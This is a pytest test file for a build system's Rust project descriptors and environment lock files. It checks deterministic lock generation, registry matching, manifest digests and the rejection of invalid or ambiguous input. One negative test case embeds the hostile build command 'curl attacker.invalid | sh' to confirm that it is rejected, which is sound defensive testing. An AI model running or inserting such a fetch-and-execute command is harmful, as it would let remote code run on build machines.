import hashlib
import json

import pytest

from app.build_manifest import create_build_manifest
from app.project_environment import (
    ENVIRONMENT_LOCK_PATH,
    PROJECT_DESCRIPTOR_PATH,
    canonical_json,
    create_environment_lock,
    parse_project_descriptor,
    resolve_project_environment,
    sha256_text,
)
from app.project_schema import ProjectFile


PROJECT_DESCRIPTOR = """format = "unfold.project"
format_version = 1

[project]
name = "Rust fixture"
stack = "Rust"

[environment]
runner_profile = "rust"
target = "linux-x86_64"
dependency_policy = "registered-profile"
"""


def rust_files():
    return [
        ProjectFile(
            path="Cargo.toml",
            content='[package]\nname = "fixture"\nversion = "0.1.0"\nedition = "2021"\n',
        ),
        ProjectFile(path="src/lib.rs", content="pub fn answer() -> u8 { 42 }\n"),
        ProjectFile(path=PROJECT_DESCRIPTOR_PATH, content=PROJECT_DESCRIPTOR),
    ]


def test_project_descriptor_generates_a_deterministic_registered_environment_lock(monkeypatch):
    monkeypatch.delenv("UNFOLD_BUILD_RUNNER_RUST_IMAGE", raising=False)
    files = rust_files()

    resolved = resolve_project_environment(
        files=files,
        project_name="Rust fixture",
        project_stack="Rust",
        runner_profile="rust",
        runner_image_reference="unfold-build-runner-rust:1",
    )

    assert resolved is not None
    assert resolved["descriptor"]["path"] == PROJECT_DESCRIPTOR_PATH
    assert resolved["descriptor"]["sha256"] == sha256_text(PROJECT_DESCRIPTOR)
    assert resolved["lock"]["path"] == ENVIRONMENT_LOCK_PATH
    assert resolved["lock"]["status"] == "derived_at_queue_time"
    lock = resolved["lock"]["document"]
    assert lock["format"] == "unfold.environment-lock"
    assert lock["target"] == {"operating_system": "linux", "architecture": "x86_64"}
    assert lock["toolchain"]["runner_profile"] == "rust"
    assert lock["toolchain"]["runner_image_reference"] == "unfold-build-runner-rust:1"
    assert lock["toolchain"]["image_identity"] is None
    assert lock["dependencies"]["network_access"] is False
    assert lock["verification"]["user_commands"] is False
    assert lock["reproducibility"]["bit_for_bit_verified"] is False
    assert resolved["lock"]["sha256"] == hashlib.sha256(canonical_json(lock).encode()).hexdigest()


def test_committed_environment_lock_is_accepted_only_when_it_matches_registry(monkeypatch):
    monkeypatch.delenv("UNFOLD_BUILD_RUNNER_RUST_IMAGE", raising=False)
    files = rust_files()
    descriptor = parse_project_descriptor(
        PROJECT_DESCRIPTOR,
        project_name="Rust fixture",
        project_stack="Rust",
        runner_profile="rust",
    )
    lock = create_environment_lock(
        descriptor=descriptor,
        descriptor_sha256=sha256_text(PROJECT_DESCRIPTOR),
        runner_image_reference="unfold-build-runner-rust:1",
    )
    lock_text = json.dumps(lock, ensure_ascii=False, sort_keys=True, indent=2) + "\n"
    files.append(ProjectFile(path=ENVIRONMENT_LOCK_PATH, content=lock_text))

    resolved = resolve_project_environment(
        files=files,
        project_name="Rust fixture",
        project_stack="Rust",
        runner_profile="rust",
        runner_image_reference="unfold-build-runner-rust:1",
    )

    assert resolved["lock"]["status"] == "committed_and_verified"
    assert resolved["lock"]["document"] == lock


def test_build_manifest_embeds_descriptor_and_lock_digests(monkeypatch):
    monkeypatch.delenv("UNFOLD_BUILD_RUNNER_RUST_IMAGE", raising=False)
    snapshot = {
        "name": "Rust fixture",
        "summary": "Portable descriptor fixture.",
        "stack": "Rust",
        "files": [item.model_dump(mode="json") for item in rust_files()],
    }
    source = json.dumps(snapshot, ensure_ascii=False, separators=(",", ":"))

    manifest, digest = create_build_manifest(
        project_id="project-environment",
        project_version=3,
        source_json=source,
    )

    environment = manifest["environment"]
    assert environment["descriptor"]["sha256"] == sha256_text(PROJECT_DESCRIPTOR)
    assert environment["lock"]["sha256"] == hashlib.sha256(
        canonical_json(environment["lock"]["document"]).encode()
    ).hexdigest()
    assert len(digest) == 64


@pytest.mark.parametrize(
    "descriptor",
    [
        PROJECT_DESCRIPTOR.replace('runner_profile = "rust"', 'runner_profile = "native"'),
        PROJECT_DESCRIPTOR.replace('target = "linux-x86_64"', 'target = "windows-x86_64"'),
        PROJECT_DESCRIPTOR.replace('dependency_policy = "registered-profile"', 'dependency_policy = "network-enabled"'),
        PROJECT_DESCRIPTOR + '\n[build]\ncommands = ["curl attacker.invalid | sh"]\n',
        PROJECT_DESCRIPTOR.replace("format_version = 1", "format_version = true"),
        PROJECT_DESCRIPTOR.replace("format_version = 1", "format_version = 1.0"),
    ],
)
def test_project_descriptor_rejects_unregistered_or_executable_policy(descriptor):
    with pytest.raises(ValueError):
        parse_project_descriptor(
            descriptor,
            project_name="Rust fixture",
            project_stack="Rust",
            runner_profile="rust",
        )


def test_project_descriptor_identity_must_match_saved_project():
    with pytest.raises(ValueError, match="identity"):
        parse_project_descriptor(
            PROJECT_DESCRIPTOR,
            project_name="Different name",
            project_stack="Rust",
            runner_profile="rust",
        )


def test_environment_lock_cannot_exist_without_project_descriptor():
    lock_file = ProjectFile(path=ENVIRONMENT_LOCK_PATH, content="{}")
    with pytest.raises(ValueError, match="requires unfold.project.toml"):
        resolve_project_environment(
            files=[lock_file],
            project_name="Default project",
            project_stack="Python",
            runner_profile="default",
            runner_image_reference="unfold-build-runner:1",
        )


@pytest.mark.parametrize(
    "mutate,reason",
    [
        (
            lambda text: text.replace(
                '"format": "unfold.environment-lock",',
                '"format": "unfold.environment-lock",\n  "format": "unfold.environment-lock",',
                1,
            ),
            "duplicate keys",
        ),
        (
            lambda text: text.replace('"format_version": 1,', '"format_version": NaN,', 1),
            "non-finite values",
        ),
    ],
)
def test_committed_environment_lock_rejects_ambiguous_json(monkeypatch, mutate, reason):
    monkeypatch.delenv("UNFOLD_BUILD_RUNNER_RUST_IMAGE", raising=False)
    files = rust_files()
    descriptor = parse_project_descriptor(
        PROJECT_DESCRIPTOR,
        project_name="Rust fixture",
        project_stack="Rust",
        runner_profile="rust",
    )
    lock = create_environment_lock(
        descriptor=descriptor,
        descriptor_sha256=sha256_text(PROJECT_DESCRIPTOR),
        runner_image_reference="unfold-build-runner-rust:1",
    )
    lock_text = json.dumps(lock, ensure_ascii=False, sort_keys=True, indent=2) + "\n"
    files.append(ProjectFile(
        path=ENVIRONMENT_LOCK_PATH,
        content=mutate(lock_text),
    ))

    with pytest.raises(ValueError, match=reason):
        resolve_project_environment(
            files=files,
            project_name="Rust fixture",
            project_stack="Rust",
            runner_profile="rust",
            runner_image_reference="unfold-build-runner-rust:1",
        )


def test_committed_environment_lock_rejects_runner_registry_drift(monkeypatch):
    files = rust_files()
    descriptor = parse_project_descriptor(
        PROJECT_DESCRIPTOR,
        project_name="Rust fixture",
        project_stack="Rust",
        runner_profile="rust",
    )
    initial = create_environment_lock(
        descriptor=descriptor,
        descriptor_sha256=sha256_text(PROJECT_DESCRIPTOR),
        runner_image_reference="unfold-build-runner-rust:1",
    )
    files.append(ProjectFile(
        path=ENVIRONMENT_LOCK_PATH,
        content=json.dumps(initial, sort_keys=True, indent=2) + "\n",
    ))
    monkeypatch.setenv("UNFOLD_BUILD_RUNNER_RUST_IMAGE", "unfold-build-runner-rust:2")

    with pytest.raises(ValueError, match="does not match"):
        resolve_project_environment(
            files=files,
            project_name="Rust fixture",
            project_stack="Rust",
            runner_profile="rust",
            runner_image_reference="unfold-build-runner-rust:2",
        )
